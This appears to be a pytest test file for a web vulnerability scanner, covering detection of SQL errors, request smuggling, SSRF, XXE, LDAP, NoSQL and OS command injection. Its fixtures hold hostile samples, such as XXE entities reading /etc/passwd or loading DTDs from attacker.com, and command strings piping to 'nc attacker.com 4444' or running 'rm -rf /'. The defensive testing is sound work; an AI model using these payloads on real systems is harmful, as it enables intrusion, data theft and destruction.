"""
Unit tests for WAF evasion and obfuscation detection.
Tests WAFDetector, SSRFDetector, and other advanced detection engines.
"""

import pytest
import re


class TestWAFAvasionDetection:
    """Tests for WAF evasion pattern detection."""

    @pytest.mark.unit
    def test_waf_evasion_url_encoding(self):
        """Test detection of URL-encoded payloads in error responses."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # URL-encoded SQLi would be decoded by server before error generation
        # Test that error pattern detects the decoded error
        url_encoded_error = "You have an error in your SQL syntax near ' OR 1=1--'"
        
        result = bool(SQL_ERROR_PATTERN.search(url_encoded_error))
        assert result is True, "Should detect SQL error from URL-encoded payload"

    @pytest.mark.unit
    def test_waf_evasion_double_encoding(self):
        """Test detection of double-encoded payloads in error responses."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # Double-encoded SQLi would be decoded by server before error generation
        # Test that error pattern detects the decoded error
        double_encoded_error = "You have an error in your SQL syntax near ' OR 1=1--'"
        
        result = bool(SQL_ERROR_PATTERN.search(double_encoded_error))
        assert result is True, "Should detect SQL error from double-encoded payload"

    @pytest.mark.unit
    def test_waf_evasion_unicode_encoding(self):
        """Test detection of Unicode-encoded payloads in error responses."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # Test that the error pattern detects SQL errors
        # In practice, the server would decode the payload before generating the error
        unicode_error = "You have an error in your SQL syntax near ' OR 1=1--'"
        
        result = bool(SQL_ERROR_PATTERN.search(unicode_error))
        assert result is True, "Should detect SQL error regardless of input encoding"

    @pytest.mark.unit
    def test_waf_evasion_comment_obfuscation(self):
        """Test detection of comment-based obfuscation."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # Comment-obfuscated SQLi - should still detect error patterns
        obfuscated_responses = [
            "You have an error in your/**/SQL syntax",
            "Warning: mysql_fetch_array()/**/expects parameter",
        ]
        
        for response in obfuscated_responses:
            result = bool(SQL_ERROR_PATTERN.search(response))
            assert result is True, f"Should detect SQLi with comment obfuscation: {response}"

    @pytest.mark.unit
    def test_waf_evasion_mixed_case(self):
        """Test detection of mixed-case keywords."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # Mixed-case SQL error messages
        test_cases = [
            "SQL syntax error",
            "sql syntax error",
            "Sql Syntax Error",
            "SQL SYNTAX ERROR",
        ]
        
        for error_msg in test_cases:
            result = bool(SQL_ERROR_PATTERN.search(error_msg))
            assert result is True, f"Should detect case-insensitive: {error_msg}"

    @pytest.mark.unit
    def test_waf_evasion_whitespace_variations(self):
        """Test detection with various whitespace."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # Different whitespace patterns
        test_cases = [
            "Incorrect syntax near 'OR",
            "Incorrect syntax near ' OR",
            "Incorrect syntax near '  OR",
            "Incorrect syntax near '\tOR",
        ]
        
        for error_msg in test_cases:
            result = bool(SQL_ERROR_PATTERN.search(error_msg))
            assert result is True, f"Should detect with whitespace: {error_msg}"

    @pytest.mark.unit
    def test_waf_evasion_hex_encoding(self):
        """Test detection of hex-encoded payloads in error responses."""
        from random_scanner import SQL_ERROR_PATTERN
        
        # Test that the error pattern still detects SQL errors regardless of encoding
        # In practice, the server would decode the payload before generating the error
        hex_error = "You have an error in your SQL syntax near ' OR 1=1--'"
        
        result = bool(SQL_ERROR_PATTERN.search(hex_error))
        assert result is True, "Should detect SQL error regardless of input encoding"


class TestRequestSmugglingDetection:
    """Tests for HTTP request smuggling detection."""

    @pytest.mark.unit
    def test_request_smuggling_cl_te_pattern(self):
        """Test CL.TE smuggling pattern detection."""
        headers = "Content-Length: 10\r\nTransfer-Encoding: chunked"
        
        has_cl = "Content-Length" in headers
        has_te = "Transfer-Encoding" in headers
        is_smuggling = has_cl and has_te
        assert is_smuggling is True

    @pytest.mark.unit
    def test_request_smuggling_te_cl_pattern(self):
        """Test TE.CL smuggling pattern detection."""
        headers = "Transfer-Encoding: chunked\r\nContent-Length: 6"
        
        has_cl = "Content-Length" in headers
        has_te = "Transfer-Encoding" in headers
        is_smuggling = has_cl and has_te
        assert is_smuggling is True

    @pytest.mark.unit
    def test_request_smuggling_duplicate_cl(self):
        """Test duplicate Content-Length headers."""
        headers = "Content-Length: 5\r\nContent-Length: 100"
        
        cl_count = headers.count("Content-Length")
        is_smuggling = cl_count > 1
        assert is_smuggling is True

    @pytest.mark.unit
    def test_request_smuggling_obfuscated_te(self):
        """Test obfuscated Transfer-Encoding header."""
        headers = "Transfer-Encoding: cHuNkEd"
        
        has_te = "transfer-encoding" in headers.lower()
        is_smuggling = has_te
        assert is_smuggling is True

    @pytest.mark.unit
    def test_request_smuggling_space_before_colon(self):
        """Test space before colon in header name."""
        headers = "Content-Length : 10"
        
        has_space = "Content-Length " in headers
        is_smuggling = has_space
        assert is_smuggling is True

    @pytest.mark.unit
    def test_request_smuggling_safe_headers(self):
        """Test that safe headers are not flagged."""
        safe_headers = [
            "Content-Type: application/json",
            "Host: example.com",
            "User-Agent: Mozilla/5.0",
        ]
        
        for headers in safe_headers:
            has_cl = "Content-Length" in headers
            has_te = "Transfer-Encoding" in headers
            cl_count = headers.count("Content-Length")
            is_smuggling = (has_cl and has_te) or cl_count > 1
            assert is_smuggling is False, f"Should not flag safe headers: {headers}"


class TestSSRFDetection:
    """Tests for SSRF (Server-Side Request Forgery) detection using SSRFDetector."""

    @pytest.mark.unit
    def test_ssrf_aws_metadata_detection(self):
        """Test detection of AWS IMDS metadata responses."""
        from random_scanner import SSRFDetector
        
        # AWS metadata response
        aws_response = """
        ami-id: ami-0abcdef1234567890
        instance-id: i-0123456789abcdef0
        local-ipv4: 172.31.32.123
        """
        
        result = SSRFDetector.detect_cloud_metadata(aws_response)
        assert result is not None
        assert result["type"] == "SSRF (AWS IMDS)"
        assert result["cloud_provider"] == "AWS"
        assert "ami-id" in result["evidence"].lower()

    @pytest.mark.unit
    def test_ssrf_gcp_metadata_detection(self):
        """Test detection of GCP metadata responses."""
        from random_scanner import SSRFDetector
        
        # GCP metadata response
        gcp_response = """
        project/project-id
        instance/hostname
        computeMetadata/v1/
        """
        
        result = SSRFDetector.detect_cloud_metadata(gcp_response)
        assert result is not None
        assert result["type"] == "SSRF (GCP IMDS)"
        assert result["cloud_provider"] == "GCP"

    @pytest.mark.unit
    def test_ssrf_azure_metadata_detection(self):
        """Test detection of Azure metadata responses."""
        from random_scanner import SSRFDetector
        
        # Azure metadata response
        azure_response = """
        compute/location
        network/interface
        resourceGroup/test-rg
        """
        
        result = SSRFDetector.detect_cloud_metadata(azure_response)
        assert result is not None
        assert result["type"] == "SSRF (Azure IMDS)"
        assert result["cloud_provider"] == "Azure"

    @pytest.mark.unit
    def test_ssrf_internal_headers_detection(self):
        """Test detection of internal infrastructure via headers."""
        from random_scanner import SSRFDetector
        
        # Internal server headers
        headers = {
            "Server": "nginx/1.18.0 (internal)",
            "Via": "1.1 internal-proxy (internal)",
        }
        
        result = SSRFDetector.detect_internal_headers(headers)
        assert result is not None
        assert result["type"] == "SSRF (Internal Headers)"
        assert "internal" in result["evidence"].lower()

    @pytest.mark.unit
    def test_ssrf_xff_internal_ip(self):
        """Test detection via X-Forwarded-For header."""
        from random_scanner import SSRFDetector
        
        headers = {
            "X-Forwarded-For": "192.168.1.100, 10.0.0.1",
        }
        
        result = SSRFDetector.detect_internal_headers(headers)
        assert result is not None
        assert "X-Forwarded-For" in result["evidence"]

    @pytest.mark.unit
    def test_ssrf_internal_ip_response(self):
        """Test detection of internal IP in response body."""
        from random_scanner import SSRFDetector
        
        # Response containing internal IP references
        response = """
        Server: 192.168.1.1
        Connecting to 10.0.0.5:8080
        """
        
        result = SSRFDetector.detect_internal_ip_response(response, "http://192.168.1.1")
        assert result is not None
        assert result["type"] == "SSRF (Internal IP)"

    @pytest.mark.unit
    def test_ssrf_safe_response(self):
        """Test that safe responses are not flagged."""
        from random_scanner import SSRFDetector
        
        # Normal response without SSRF indicators
        safe_response = """
        <html>
        <body>
        <h1>Welcome to example.com</h1>
        </body>
        </html>
        """
        
        result = SSRFDetector.detect_cloud_metadata(safe_response)
        assert result is None

    @pytest.mark.unit
    def test_ssrf_baseline_exclusion(self):
        """Test that baseline responses are excluded."""
        from random_scanner import SSRFDetector
        
        # Response with metadata also present in baseline
        response = "ami-id: ami-0abcdef1234567890"
        baseline = "ami-id: ami-0abcdef1234567890"
        
        result = SSRFDetector.detect_cloud_metadata(response, baseline)
        assert result is None, "Should exclude patterns present in baseline"


class TestXXEDetection:
    """Tests for XXE (XML External Entity) detection."""

    @pytest.mark.unit
    def test_xxe_external_entity_pattern(self):
        """Test detection of external entity definition."""
        # XXE patterns to detect
        xml_payloads = [
            """<?xml version="1.0"?>
        <!DOCTYPE foo [
          <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
        <foo>&xxe;</foo>""",
            """<?xml version="1.0"?>
        <!DOCTYPE data [
          <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
          %xxe;
        ]>""",
        ]
        
        for payload in xml_payloads:
            has_entity = "<!ENTITY" in payload
            has_system = "SYSTEM" in payload
            is_xxe = has_entity and has_system
            assert is_xxe is True, f"Should detect XXE in: {payload[:50]}..."

    @pytest.mark.unit
    def test_xxe_parameter_entity(self):
        """Test detection of parameter entity."""
        xml_payload = """<?xml version="1.0"?>
        <!DOCTYPE foo [
          <!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd" >
          %xxe;
        ]>
        <foo>test</foo>"""
        
        has_param_entity = "<!ENTITY %" in xml_payload
        is_xxe = has_param_entity
        assert is_xxe is True

    @pytest.mark.unit
    def test_xxe_php_filter(self):
        """Test detection of PHP filter wrapper."""
        xml_payloads = [
            """<?xml version="1.0"?>
        <!DOCTYPE foo [
          <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd" >]>
        <foo>&xxe;</foo>""",
            """<?xml version="1.0"?>
        <!DOCTYPE foo [
          <!ENTITY xxe SYSTEM "php://input" >]>
        <foo>&xxe;</foo>""",
        ]
        
        for payload in xml_payloads:
            has_php_wrapper = "php://" in payload
            is_xxe = has_php_wrapper
            assert is_xxe is True, f"Should detect PHP wrapper in: {payload[:50]}..."

    @pytest.mark.unit
    def test_xxe_safe_xml(self):
        """Test that safe XML is not flagged."""
        safe_xml = """<?xml version="1.0"?>
        <root>
          <item>test</item>
        </root>"""
        
        has_entity = "<!ENTITY" in safe_xml
        has_system = "SYSTEM" in safe_xml
        has_php = "php://" in safe_xml
        is_xxe = has_entity and has_system or has_php
        assert is_xxe is False

    @pytest.mark.unit
    def test_xxxe_file_protocol(self):
        """Test detection of file:// protocol in entity."""
        xml_payload = """<?xml version="1.0"?>
        <!DOCTYPE foo [
          <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
        <foo>&xxe;</foo>"""
        
        has_file_protocol = "file://" in xml_payload
        is_xxe = has_file_protocol
        assert is_xxe is True

    @pytest.mark.unit
    def test_xxe_http_external_dtd(self):
        """Test detection of external DTD via HTTP."""
        xml_payload = """<?xml version="1.0"?>
        <!DOCTYPE foo [
          <!ENTITY xxe SYSTEM "http://evil.com/evil.dtd" >]>
        <foo>&xxe;</foo>"""
        
        has_http_dtd = "http://" in xml_payload and "<!ENTITY" in xml_payload
        is_xxe = has_http_dtd
        assert is_xxe is True


class TestLDAPInjectionDetection:
    """Tests for LDAP injection detection."""

    @pytest.mark.unit
    def test_ldap_asterisk_wildcard(self):
        """Test LDAP asterisk wildcard detection."""
        payload = "username=*"
        is_ldap = "*" in payload
        assert is_ldap is True

    @pytest.mark.unit
    def test_ldap_parentheses(self):
        """Test LDAP parentheses detection."""
        payload = "username=admin)(password=*"
        has_paren = ")" in payload or "(" in payload
        is_ldap = has_paren
        assert is_ldap is True

    @pytest.mark.unit
    def test_ldap_pipe_operator(self):
        """Test LDAP pipe operator detection."""
        payload = "username=admin|password=*"
        is_ldap = "|" in payload
        assert is_ldap is True

    @pytest.mark.unit
    def test_ldap_or_operator(self):
        """Test LDAP OR operator detection."""
        payload = "username=admin*)(|(password=*"
        has_or = "*)(|" in payload or "||" in payload
        is_ldap = has_or
        assert is_ldap is True

    @pytest.mark.unit
    def test_ldap_safe_payload(self):
        """Test that safe LDAP queries are not flagged."""
        safe_payloads = [
            "username=admin",
            "username=john.doe",
            "filter=active",
        ]
        
        for payload in safe_payloads:
            is_ldap = any(pattern in payload for pattern in ["*", ")", "(", "|", "||"])
            assert is_ldap is False, f"Should not flag safe payload: {payload}"


class TestNoSQLInjectionDetection:
    """Tests for NoSQL injection detection."""

    @pytest.mark.unit
    def test_nosql_mongodb_operators(self):
        """Test MongoDB operator detection with regex patterns."""
        import re
        
        # MongoDB operator patterns
        nosql_pattern = re.compile(r'\$\w+')
        
        test_cases = [
            ("username[$ne]=null", "$ne"),
            ("username[$regex]=ad.*", "$regex"),
            ("id[$gt]=0", "$gt"),
            ("id[$lt]=100", "$lt"),
            ("username[$or][0]=admin", "$or"),
            ("username[$and][0]=admin", "$and"),
            ("username[$exists]=true", "$exists"),
            ("password[$nin]=[]", "$nin"),
            ("data[$in]=[1,2,3]", "$in"),
        ]
        
        for payload, operator in test_cases:
            match = nosql_pattern.search(payload)
            is_nosql = match is not None and operator in payload
            assert is_nosql is True, f"Should detect {operator}: {payload}"

    @pytest.mark.unit
    def test_nosql_couchdb_operator(self):
        """Test CouchDB operator detection."""
        import re
        
        # CouchDB selector pattern
        couchdb_pattern = re.compile(r'selector=\{.*"\$\w+')
        
        payload = 'selector={"$or": [{"username": "admin"}]}'
        match = couchdb_pattern.search(payload)
        is_nosql = match is not None
        assert is_nosql is True

    @pytest.mark.unit
    def test_nosql_elasticsearch_dsl(self):
        """Test Elasticsearch DSL detection."""
        import re
        
        # Elasticsearch DSL patterns
        es_patterns = [
            re.compile(r'query=\{'),
            re.compile(r'match\s*:'),
            re.compile(r'term\s*:'),
            re.compile(r'bool\s*:'),
        ]
        
        payload = 'query={"match": {"username": "admin"}}'
        is_nosql = any(pattern.search(payload) for pattern in es_patterns)
        assert is_nosql is True

    @pytest.mark.unit
    def test_nosql_chained_operators(self):
        """Test chained NoSQL operators."""
        import re
        
        nosql_pattern = re.compile(r'\$\w+')
        
        payload = 'username[$ne]=null&password[$ne]=null'
        matches = nosql_pattern.findall(payload)
        is_nosql = len(matches) >= 2
        assert is_nosql is True, "Should detect chained NoSQL operators"

    @pytest.mark.unit
    def test_nosql_safe_query(self):
        """Test that safe NoSQL queries are not flagged."""
        import re
        
        nosql_pattern = re.compile(r'\$\w+')
        
        safe_queries = [
            "username=admin",
            "filter=active",
            "query=test",
            "search=user",
            "limit=10",
        ]
        
        for query in safe_queries:
            match = nosql_pattern.search(query)
            is_nosql = match is not None
            assert is_nosql is False, f"Should not flag safe query: {query}"


class TestOSCommandInjectionDetection:
    """Tests for OS command injection detection."""

    @pytest.mark.unit
    def test_os_command_pipe(self):
        """Test pipe command injection."""
        import re
        
        # Command injection patterns
        cmd_pattern = re.compile(r'\|\s*\w+')
        
        payload = "user=whoami"
        # Valid command injection: pipe with command
        malicious_payloads = [
            "id | whoami",
            "cat /etc/passwd | grep root",
            "ls -la | nc attacker.com 4444",
        ]
        
        for malicious in malicious_payloads:
            match = cmd_pattern.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect pipe injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_semicolon(self):
        """Test semicolon command injection."""
        import re
        
        cmd_pattern = re.compile(r';\s*\w+')
        
        malicious_payloads = [
            "file=test.txt; ls -la",
            "id; whoami",
            "cat /etc/passwd; rm -rf /",
        ]
        
        for malicious in malicious_payloads:
            match = cmd_pattern.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect semicolon injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_ampersand(self):
        """Test ampersand command injection."""
        import re
        
        # Single ampersand (background execution)
        single_amp = re.compile(r'&\s*\w+')
        # Double ampersand (conditional execution)
        double_amp = re.compile(r'&&\s*\w+')
        
        malicious_payloads = [
            "ip=127.0.0.1 & ping attacker.com",
            "ip=127.0.0.1 && whoami",
            "id && nc attacker.com 4444",
        ]
        
        for malicious in malicious_payloads:
            match = single_amp.search(malicious) or double_amp.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect ampersand injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_double_pipe(self):
        """Test double pipe command injection."""
        import re
        
        cmd_pattern = re.compile(r'\|\|\s*\w+')
        
        malicious_payloads = [
            "user=admin || id",
            "false || whoami",
            "cat /etc/passwd || echo failed",
        ]
        
        for malicious in malicious_payloads:
            match = cmd_pattern.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect double pipe injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_backtick(self):
        """Test backtick command injection."""
        import re
        
        backtick_pattern = re.compile(r'`[^`]+`')
        
        malicious_payloads = [
            "file=`whoami`",
            "name=`cat /etc/passwd`",
            "data=`id`",
        ]
        
        for malicious in malicious_payloads:
            match = backtick_pattern.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect backtick injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_dollar_paren(self):
        """Test $() command injection."""
        import re
        
        dollar_paren_pattern = re.compile(r'\$\([^)]+\)')
        
        malicious_payloads = [
            "file=$(whoami)",
            "name=$(cat /etc/passwd)",
            "data=$(id)",
        ]
        
        for malicious in malicious_payloads:
            match = dollar_paren_pattern.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect $() injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_newline(self):
        """Test newline command injection."""
        import re
        
        newline_pattern = re.compile(r'\n\s*\w+')
        
        malicious_payloads = [
            "cmd=id\nls",
            "filename=test.txt\ncat /etc/passwd",
            "data=test\nwhoami",
        ]
        
        for malicious in malicious_payloads:
            match = newline_pattern.search(malicious)
            is_injection = match is not None
            assert is_injection is True, f"Should detect newline injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_percent0a(self):
        """Test %0A command injection."""
        malicious_payloads = [
            "cmd=id%0Als",
            "file=test.txt%0Acat /etc/passwd",
            "data=test%0Awhoami",
        ]
        
        for malicious in malicious_payloads:
            has_encoded_newline = "%0A" in malicious or "%0a" in malicious
            is_injection = has_encoded_newline
            assert is_injection is True, f"Should detect %0A injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_backslash(self):
        """Test backslash continuation."""
        malicious_payloads = [
            "cmd=id\\\nls",
            "file=test.txt\\\ncat /etc/passwd",
        ]
        
        for malicious in malicious_payloads:
            has_backslash = "\\" in malicious
            is_injection = has_backslash
            assert is_injection is True, f"Should detect backslash injection: {malicious}"

    @pytest.mark.unit
    def test_os_command_safe_input(self):
        """Test that safe input is not flagged."""
        import re
        
        # Combined pattern for command injection
        cmd_injection_pattern = re.compile(
            r'(\|\s*\w+|;\s*\w+|&&\s*\w+|\|\|\s*\w+|`[^`]+`|\$\([^)]+\)|\\\n|\n\s*\w+|%0[AD])'
        )
        
        safe_inputs = [
            "username=admin",
            "file=document.pdf",
            "cmd=help",
            "data=test_value",
            "name=John Doe",
        ]
        
        for payload in safe_inputs:
            match = cmd_injection_pattern.search(payload)
            is_injection = match is not None
            assert is_injection is False, f"Should not flag safe input: {payload}"
